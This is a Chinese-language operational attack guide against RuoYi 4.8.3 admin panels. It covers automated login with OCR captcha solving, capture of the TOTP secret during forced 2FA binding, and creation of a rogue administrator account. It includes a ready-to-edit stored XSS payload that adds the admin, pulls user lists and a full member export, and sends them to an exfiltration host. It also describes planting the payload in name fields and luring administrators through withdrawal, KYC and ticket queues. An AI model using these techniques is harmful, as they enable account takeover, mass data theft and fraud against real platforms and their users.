# RuoYi 4.8.3 登录 / 图码 / 2FA 绑定（字段级）

## 登录流程

```
GET  /login                                   -> 页面（含 captchaEnabled、captchaType）
GET  /captcha/captchaImage?type=char&s=<rand> -> 220x70 JPEG，Set-Cookie: JSESSIONID=...
POST /login  {username, password, validateCode, rememberMe=false}
```

返回分支：

- `{"code":0}` → 成功，跳 `/index`
- `{"code":200,"step":"google_verify","ticket":"..."}` → 已绑 2FA，`POST /login/google-verify {ticket, googleCode}`
- `{"code":200,"step":"google_bind","redirectUrl":"/google_bind"}` → 该账号首次登录，强制绑定
- `{"msg":"用户不存在/密码错误","code":500}` → 账号或口令错（**验证码已通过**）
- `{"msg":"验证码错误","code":500}` → 先查字段名是不是写成了 `captcha`

## 图码

- ddddocr：`ocr.classification(jpeg_bytes)`，4 字符；失败重试 3–6 次。
- 验证码答案存在 JSESSIONID 会话里，不需要 uuid 参数。

## 2FA 绑定（关键）

1. `GET <redirectUrl>` → 绑定页 HTML。
2. 页面里二维码可能是 `src="data:image/png;base64,..."` 或 `src="/xxx.png"`；两种都取。
3. `pyzbar.decode(Image.open(BytesIO(b)))` → `otpauth://totp/<issuer>:<user>?secret=<BASE32>`。
4. 正则抽 `secret=([A-Z2-7]+)`，存文件。
5. `pyotp.TOTP(secret).now()` → 6 位码 → 提交绑定（参数名常见 `googleCode` / `code`，端点试 `/google_bind`、`/google/bind`）。
6. 绑定完成后重新登录，走 `google_verify`，用同一 secret 生成码即可。

## 建号

```
POST /system/user/add
userName=sysadm&nickName=sysadm&password=<已知强口令>
&email=x@y.z&phonenumber=<任意>&sex=0&status=0&deptId=100&roleIds=1&postIds=&remark=
```

## XSS 载荷骨架（可直接改）

```js
(function(){
function send(p,tag,t){try{fetch('https://EXFIL_HOST/log?p='+encodeURIComponent(p)+'&tag='+encodeURIComponent(tag),{method:'POST',mode:'no-cors',headers:{'Content-Type':'application/octet-stream'},body:t})}catch(e){}}
function get(u,tag,cb){var x=new XMLHttpRequest();x.open('GET',u,true);x.withCredentials=true;x.setRequestHeader('X-Requested-With','XMLHttpRequest');x.onload=function(){if(x.response)send(u+':'+x.status,tag,String(x.response).slice(0,400000));if(cb)cb()};x.onerror=function(){if(cb)cb()};x.send()}
function post(u,tag,b){var x=new XMLHttpRequest();x.open('POST',u,true);x.withCredentials=true;x.setRequestHeader('X-Requested-With','XMLHttpRequest');x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');x.onload=function(){if(x.response)send(u+':'+x.status,tag,String(x.response).slice(0,200000))};x.send(b)}
post('/system/user/add','addAdmin','userName=sysadm&nickName=sysadm&password=<PASS>&status=0&deptId=100&roleIds=1&postIds=');
get('/system/user/list?pageNum=1&pageSize=100','userList');
get('/fm/member/mgmt/exportAll','expALL');
})();
```

## 注入点与布设

- 后台列表会渲染的字段：姓名、昵称、收件地址；服务端常不过滤，长度上限 32 字符左右。
- 字段长度不够时用短链（is.gd 等）指向载荷；必须 HTTPS + 有效证书，否则混合内容被浏览器拦。
- 证书可用 `certbot certonly --standalone -d <ip>.sslip.io` 拿 Let's Encrypt。
- 改载荷后必须让管理员重新加载页面；日志里看 `/js` 重新拉取判断是否已更新。

## 待办队列扳机（把管理员拉回后台）

- 提现：`GET/POST /user/withdraw-account`（注意不在 `/fm/app` 前缀下）绑卡 → `POST /fm/app/withdraw/submit {accountId, amount}`；平台通常 `minAmount=100`、`feeRate=10`、窗口 `10:00–16:00`。
- 待审 KYC：把载荷写进姓名栏提交，进审核队列。
- 客服工单：客服会把解封/申诉转到管理员待办。
- 会员列表页：管理员每天会刷的那一页，载荷挂在昵称/姓名列。
- 管理员作息可从 XSS 回连时间戳反推（实测早 08:20–09:00、晚 22:00–23:00 两段最活跃）。
